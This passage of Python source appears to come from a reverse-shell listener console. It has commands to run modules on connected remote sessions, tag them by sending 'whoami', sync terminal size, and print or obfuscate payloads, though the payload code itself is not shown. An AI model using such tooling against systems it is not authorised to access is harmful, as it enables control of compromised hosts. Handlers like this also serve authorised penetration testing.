                grouped.setdefault(cat, {})[accent(name)] = f"{cls.description}  {platform_badge(cls.platform)}"
            print_report_box("Modules", grouped)
        else:
            data = {accent(name): f"{cls.description}  {platform_badge(cls.platform)}" for name, cls in modules.items()}
            print_report_box("Modules", data)

    def _cmd_ifconfig(self) -> None:
        from koi.utils.ui import print_table
        try:
            raw = subprocess.check_output(
                ["ip", "-o", "addr", "show"], text=True, stderr=subprocess.DEVNULL,
            )
            link_raw = subprocess.check_output(
                ["ip", "-o", "link", "show"], text=True, stderr=subprocess.DEVNULL,
            )
        except (FileNotFoundError, subprocess.CalledProcessError):
            notify('error', "Could not run ip addr show.")
            return

        ifaces: dict[str, dict] = {}
        for line in raw.splitlines():
            m = re.search(r'^\d+:\s+(\S+)\s+(\S+)\s+(\S+)', line)
            if not m:
                continue
            name, family, addr = m.group(1), m.group(2), m.group(3)
            if name == "lo":
                continue
            entry = ifaces.setdefault(name, {"addrs": []})
            entry["addrs"].append((family, addr))

        for line in link_raw.splitlines():
            lm = re.search(r'^\d+:\s+(\S+):', line)
            if not lm:
                continue
            name = lm.group(1)
            if name not in ifaces:
                continue
            state_m = re.search(r'state\s+(\S+)', line)
            if state_m:
                ifaces[name]["state"] = state_m.group(1)
            mac_m = re.search(r'link/ether\s+([0-9a-f:]{17})', line)
            if mac_m:
                ifaces[name]["mac"] = mac_m.group(1)

        if not ifaces:
            notify('status', muted("No interfaces found (excluding loopback)."))
            return

        rows = []
        for name, info in ifaces.items():
            v4 = []
            v6 = []
            for family, addr in info["addrs"]:
                if family == "inet":
                    v4.append(addr)
                else:
                    v6.append(addr)
            rows.append([
                accent(name),
                info.get("state", "?"),
                info.get("mac", ""),
                ", ".join(v4),
                ", ".join(v6),
            ])
        print_table("Interfaces", ["iface", "state", "mac", "ipv4", "ipv6"], rows)

    def _cmd_run(self, mod_name: str, ref: str, mod_args: list) -> None:
        sess = self._require_alive_session(ref)
        if sess is None:
            return
        sid = sess.id

        mod_cls = get_module(mod_name)
        if mod_cls is None:
            available = ", ".join(load_modules().keys()) or "none"
            notify('error', f"Module {accent(mod_name)} not found.")
            notify('status', muted(f"Available: {available}"))
            return

        if not mod_cls.supports(sess.os_type):
            badge = platform_badge(mod_cls.platform)
            os_label = sess.os_label()
            notify('error', f"Module {accent(mod_name)} {badge} is not compatible with session {accent(f'#{sid}')} ({os_label}).")
            return

        notify('info', f"Running module {accent(mod_name)} on session {accent(f'#{sid}')}...")
        old_handler = signal.getsignal(signal.SIGINT)
        signal.signal(signal.SIGINT, lambda *_: (_ for _ in ()).throw(KeyboardInterrupt()))
        logger = self._ensure_logger(sess)
        sess.attach_logger(logger)
        try:
            mod = mod_cls(session=sess, args=mod_args, logger=logger)
            mod.run_module()
        except KeyboardInterrupt:
            print()
            notify('warning', "Module interrupted.")
            if logger:
                logger.log_event(f"module_interrupted  {mod_name}")
        except Exception as exc:
            notify('error', f"Module raised an exception: {exc}")
            if logger:
                logger.log_event(f"module_error  {mod_name}  {exc}")
        finally:
            signal.signal(signal.SIGINT, old_handler)

    def _cmd_setshell(self, ref: str, os_arg: str) -> None:
        self._prune()
        sess = self._resolve_session(ref)
        if sess is None:
            notify('error', f"Session {accent(ref)} not found.")
            return
        sid = sess.id

        os_type = resolve_os_type(os_arg)
        if os_type is None:
            valid = ", ".join(sorted(OS_ALIASES.keys()))
            notify('error', f"Unknown OS type {accent(os_arg)!r}.  Valid: {muted(valid)}")
            return

        old = sess.os_label()
        sess.set_os_type(os_type)

        notify('success',
            f"Session {accent(f'#{sid}')} OS set: {old} -> {sess.os_label()}")

    def _cmd_tag(self, ref: str, tag: Optional[str]) -> None:
        sess = self._resolve_session(ref)
        if sess is None:
            notify('error', f"Session {accent(ref)} not found.")
            return

        if tag == "-":
            sess.tag = None
            notify('success', f"Tag cleared for session {accent(f'#{sess.id}')}.")
            return

        if tag is None:
            tag = self._fetch_hostname(sess)
            if tag is None:
                notify('error', f"Could not fetch hostname for session {accent(f'#{sess.id}')}.")
                return

        if tag.isdigit():
            notify('error', f"Tag {accent(tag)!r} is numeric and would be unreachable (ids resolve first).")
            return
        conflict = next((s for s in self._snapshot() if s.tag == tag and s.id != sess.id), None)
        if conflict:
            notify('error', f"Tag {accent(tag)!r} already used by session {accent(f'#{conflict.id}')}.")
            return
        sess.tag = tag
        notify('success', f"Session {accent(f'#{sess.id}')} tagged as {accent(tag)}.")

    _ANSI_RE = re.compile(r'\x1b\[[0-9;]*[A-Za-z]|\x1b\[\?[0-9]+[hl]')

    def _fetch_hostname(self, sess: Session) -> Optional[str]:
        if not sess.alive:
            return None
        cmd = "whoami\n" if sess.os_type != "windows_cmd" else "whoami\r\n"
        try:
            with Spinner("Fetching hostname..."), sess.io(holder="tag", timeout=2):
                self._drain(sess, 0.3)
                sess.send(cmd.encode(sess.encoding, errors="replace"))
                response = self._drain_capture(sess, 1.5)
        except SessionBusy:
            notify('error', f"Session {accent(f'#{sess.id}')} is busy.")
            return None
        clean = self._ANSI_RE.sub('', response)
        for line in clean.splitlines():
            line = line.strip()
            if not line:
                continue
            if "whoami" in line.lower():
                continue
            if line.endswith(("$", ">", "#", ">>")) or re.search(r'[#$>]\s*$', line):
                continue
            return line
        return None

    def _cmd_payload(self, iface: Optional[str] = None) -> None:
        print_payloads(iface, self.port)

    def _cmd_obfuscate(self, iface: Optional[str] = None) -> None:
        run_obfuscate_ui(iface, self.port)

    def _cmd_config(self) -> None:
        run_config_ui()

    def _flush_pending_notifications(self) -> None:
        with self._notif_lock:
            pending = self._pending_notifications[:]
            self._pending_notifications.clear()
        for msg_type, text in pending:
            notify(msg_type, text)

    def _drain(self, sess: Session, duration: float = 0.5) -> None:
        with sess.io(holder="drain"):
            deadline = time.monotonic() + duration
            while True:
                remaining = deadline - time.monotonic()
                if remaining <= 0:
                    break
                try:
                    if recv_ready(sess.conn, min(remaining, 0.05)):
                        if sess.conn.recv(SOCKET_BUFFER_SIZE) == b"":
                            sess.alive = False
                            break
                except OSError:
                    break

    def _drain_capture(self, sess: Session, duration: float = 0.5) -> str:
        buf = b""
        with sess.io(holder="drain"):
            deadline = time.monotonic() + duration
            while True:
                remaining = deadline - time.monotonic()
                if remaining <= 0:
                    break
                try:
                    if recv_ready(sess.conn, min(remaining, 0.05)):
                        chunk = sess.conn.recv(SOCKET_BUFFER_SIZE)
                        if chunk == b"":
                            sess.alive = False
                            break
                        buf += chunk
                except OSError:
                    break
        return buf.decode("utf-8", errors="replace")

    def _sync_winsize(self, sess: Session) -> None:
        try:
            cols, rows = shutil.get_terminal_size()
        except Exception:
            return
        sess.send(f"stty rows {rows} cols {cols} 2>/dev/null\n".encode())

    def _poll_winch(self, sess: Session) -> None:
        # Handler must not touch the socket: applied from the interact loop instead.
        if not self._winch_pending:
            return
        self._winch_pending = False
        if sess.os_type in ("windows_cmd", "windows_ps"):
            return
        self._sync_winsize(sess)